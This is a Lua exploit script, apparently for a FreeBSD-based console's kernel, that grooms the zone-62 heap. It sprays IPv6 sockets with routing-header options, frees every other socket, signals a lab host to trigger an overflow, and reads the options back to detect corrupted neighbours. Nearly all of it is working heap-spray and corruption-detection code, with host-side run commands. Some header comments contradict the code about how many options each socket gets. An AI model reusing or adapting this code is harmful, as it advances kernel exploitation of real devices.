-- N1 game-process adjacency probe -- ZONE-62 variant (small-zone plan B).
-- WHY zone 62: each socket's pktopts container is 208B (zone 254); if the rthdr victim
-- is ALSO zone 254 it interleaves with pktopts so a freed rthdr neighbors a live pktopts,
-- not a live rthdr -> RTHDR readback can't see the hit. Sizing victims to 56B (zone 62)
-- separates them from the 254-zone containers into a CONTIGUOUS run of same-type objects,
-- so checkerboard holes neighbor live rthdrs and the zone-62 overflow corrupts one.
--
-- Per socket we set 4 zone-62 sticky options (RTHDR/HOPOPTS/DSTOPTS/RTHDRDSTOPTS), each a
-- 56B malloc with a length byte at offset 1 -> ~4x victims within the ~126 fd cap. The
-- overflow's magic ~M = ff 7f ff ff lands on a victim's byte[0..3]: byte[1]=0x7f -> the
-- option's hdr-len -> getsockopt returns (0x7f+1)*8 = 1024 (clean=56) = detectable balloon.
--
-- HOST: sudo M_TAIL=14 PIN=<n> ./fire_n1.sh <core>   (m_tail=14 -> malloc 62 = zone 62)
-- EDIT PIN_CORE per run. send: python3 send_lua.py 10.64.0.2 9026 n1_probe.lua

syscall.resolve({
  getpid = 20, socket = 97, setsockopt = 105, getsockopt = 0x76,
  sendto = 0x85, nanosleep = 240, close = 6, cpuset_setaffinity = 0x1e8,
})

local PIN_CORE   = 0          -- sweep 0..6
local SPRAY_N    = 512        -- caps at ~126 (fd table limit)
local AF_INET, AF_INET6, SOCK_DGRAM = 2, 0x1c, 2
local IPPROTO_IPV6 = 41
local IPV6_HOPOPTS, IPV6_DSTOPTS, IPV6_RTHDR, IPV6_RTHDRDSTOPTS = 49, 50, 51, 57
local VLEN = 56               -- 56B = zone 62; hdr-len byte = 56/8-1 = 6
local SENTINEL = 0xa1
local OUTCAP = 0x420          -- hold a ballooned (0x7f -> 1024) read
local HOST = { 10, 64, 0, 1 }
local SIG_PORT = 9999
local CPU_LEVEL_WHICH, CPU_WHICH_TID, CPUSET_SIZE = 3, 1, 16
-- RTHDR is the ONLY unprivileged sizeable sticky option (HOPOPTS/DSTOPTS=EPERM,
-- RTHDRDSTOPTS=EINVAL on 14.00) -> 1 zone-62 victim per socket (~63 live after groom).
-- The win is zone SEPARATION: pktopts(254) stays out of zone 62, so our rthdrs form a
-- contiguous run and checkerboard holes actually neighbor live rthdrs.
local OPTS = { IPV6_RTHDR }

local function num(x) if type(x) == "number" then return x end return x:tonumber() end
local function errstr() if get_error_string then return tostring(get_error_string()) end return "?" end
local function zero(p, n) for i = 0, n - 1, 8 do memory.write_qword(p + i, 0) end end

local function sockaddr_in(ip, port)
  local sa = memory.alloc(16); zero(sa, 16)
  memory.write_byte(sa + 0, 16)
  memory.write_byte(sa + 1, AF_INET)
  memory.write_byte(sa + 2, bit32.band(bit32.rshift(port, 8), 0xff))
  memory.write_byte(sa + 3, bit32.band(port, 0xff))
  for i = 1, 4 do memory.write_byte(sa + 3 + i, ip[i]) end
  return sa
end

-- build a valid 56B IPv6 routing header type 0 (ip6r_len=6, 3 addresses, 0xa1 fill)
local function make_rthdr()
  local b = memory.alloc(VLEN)
  for i = 0, VLEN - 1 do memory.write_byte(b + i, i >= 8 and SENTINEL or 0) end
  memory.write_byte(b + 1, 6)   -- ip6r_len = 6 -> (6+1)*8 = 56
  memory.write_byte(b + 2, 0)   -- type 0
  memory.write_byte(b + 3, 3)   -- segleft = 3 (<= #addrs)
  return b
end

-- build a valid 56B IPv6 hop-by-hop/dest options header (len=6, one PadN filling 54B)
local function make_opts()
  local b = memory.alloc(VLEN); zero(b, VLEN)
  memory.write_byte(b + 0, 0)   -- nxt (ignored by setsockopt)
  memory.write_byte(b + 1, 6)   -- hdr ext len = 6 -> 56B
  memory.write_byte(b + 2, 1)   -- PadN option type
  memory.write_byte(b + 3, VLEN - 4) -- PadN length (52) -> fills to 56
  for i = 4, VLEN - 1 do memory.write_byte(b + i, 0) end
  return b
end

function main()
  print("[N1G] pid=" .. num(syscall.getpid()) .. " fw=" .. tostring(FW_VERSION) .. " pin_core=" .. PIN_CORE .. " zone=62")

  local mask = memory.alloc(CPUSET_SIZE); zero(mask, CPUSET_SIZE)
  memory.write_byte(mask + math.floor(PIN_CORE / 8), bit32.lshift(1, PIN_CORE % 8))
  local pr = num(syscall.cpuset_setaffinity(CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, mask))
  print("[N1G] pin ret=" .. pr .. (pr ~= 0 and (" err=" .. errstr()) or ""))
  if pr ~= 0 then print("[N1G] pin FAILED -> abort"); return end

  local rthdr, opts = make_rthdr(), make_opts()
  local function tmpl(ot) return ot == IPV6_RTHDR and rthdr or opts end

  -- reserve the signal socket BEFORE the spray (fd cap ~126; usock-after-spray fails)
  local usock = num(syscall.socket(AF_INET, SOCK_DGRAM, 0))
  if usock < 0 then print("[N1G] usock FAILED -> abort"); return end

  -- 2. spray: each socket gets 4 zone-62 option buffers (contiguous same-size run)
  local fds, full = {}, 0
  for _ = 1, SPRAY_N do
    local s = num(syscall.socket(AF_INET6, SOCK_DGRAM, 0))
    if s < 0 or s >= 0x10000 then break end
    local okall = true
    for _, ot in ipairs(OPTS) do
      if num(syscall.setsockopt(s, IPPROTO_IPV6, ot, tmpl(ot), VLEN)) ~= 0 then okall = false end
    end
    fds[#fds + 1] = s
    if okall then full = full + 1 end
  end
  print(string.format("[N1G] sprayed=%d full-ok=%d (%d zone-62 opts each)", #fds, full, #OPTS))
  if #fds == 0 then print("[N1G] no victims -> abort"); return end

  -- 2b. checkerboard: close alternate sockets -> zone-62 holes beside live victims
  local live, freed = {}, 0
  for i = 1, #fds do
    if i % 2 == 0 then live[#live + 1] = fds[i]
    else syscall.close(fds[i]); freed = freed + 1 end
  end
  print(string.format("[N1G] groom: freed=%d holes, live=%d sockets (%d zone-62 victims)", freed, #live, #live * #OPTS))

  -- 3. signal host to fire the overflow
  local sa = sockaddr_in(HOST, SIG_PORT)
  local sig1 = memory.alloc(1); memory.write_byte(sig1, 0x4e)
  print("[N1G] signal sendto ret=" .. num(syscall.sendto(usock, sig1, 1, 0, sa, 16)))

  -- 4. wait for overflow
  local ts = memory.alloc(0x10); memory.write_qword(ts, 6); memory.write_qword(ts + 8, 0)
  syscall.nanosleep(ts, 0)

  -- 5. read back every option of every live socket; a hit = returned len != VLEN
  local base = memory.alloc(OUTCAP)
  local lp = memory.alloc(4)
  local hits, hitType, hitSock, hitLen, hitHex = 0, -1, -1, -1, ""
  for m = 1, #live do
    for _, ot in ipairs(OPTS) do
      zero(base, OUTCAP); memory.write_dword(lp, OUTCAP)
      local gr = num(syscall.getsockopt(live[m], IPPROTO_IPV6, ot, base, lp))
      local len = num(memory.read_dword(lp))
      -- hit = a BALLOON: magic sets byte[1]=0x7f -> (0x7f+1)*8=1024 > 56. Require
      -- getsockopt success + len>VLEN so unset/failed options (len 0 or error) don't trip.
      if gr == 0 and len > VLEN then
        hits = hits + 1
        if hitType < 0 then
          hitType, hitSock, hitLen = ot, m - 1, len
          local n = math.min(len > 0 and len or OUTCAP, 0x60)
          for i = 0, n - 1 do hitHex = hitHex .. string.format("%02x", num(memory.read_byte(base + i))) end
        end
      end
    end
  end

  local summary = string.format("N1G core=%d zone=62 hits=%d (live=%d x %d) firstType=%d sock=%d len=%d",
    PIN_CORE, hits, #live, #OPTS, hitType, hitSock, hitLen)
  print("[N1G] " .. summary)
  if hitType >= 0 then print("[N1G] HIT bytes=" .. hitHex) end
  print("[N1G] VERDICT " .. (hits > 0 and "ADJACENCY HIT (len changed) -- OOB read / corruption live" or "clean -- missed; try another PIN_CORE"))

  local sb = memory.alloc(#summary + 1)
  for i = 1, #summary do memory.write_byte(sb + i - 1, summary:byte(i)) end
  syscall.sendto(usock, sb, #summary, 0, sa, 16)
  syscall.close(usock)
  for m = 1, #live do syscall.close(live[m]) end
  print("[N1G] closed " .. #live .. " live fds")
end
main()
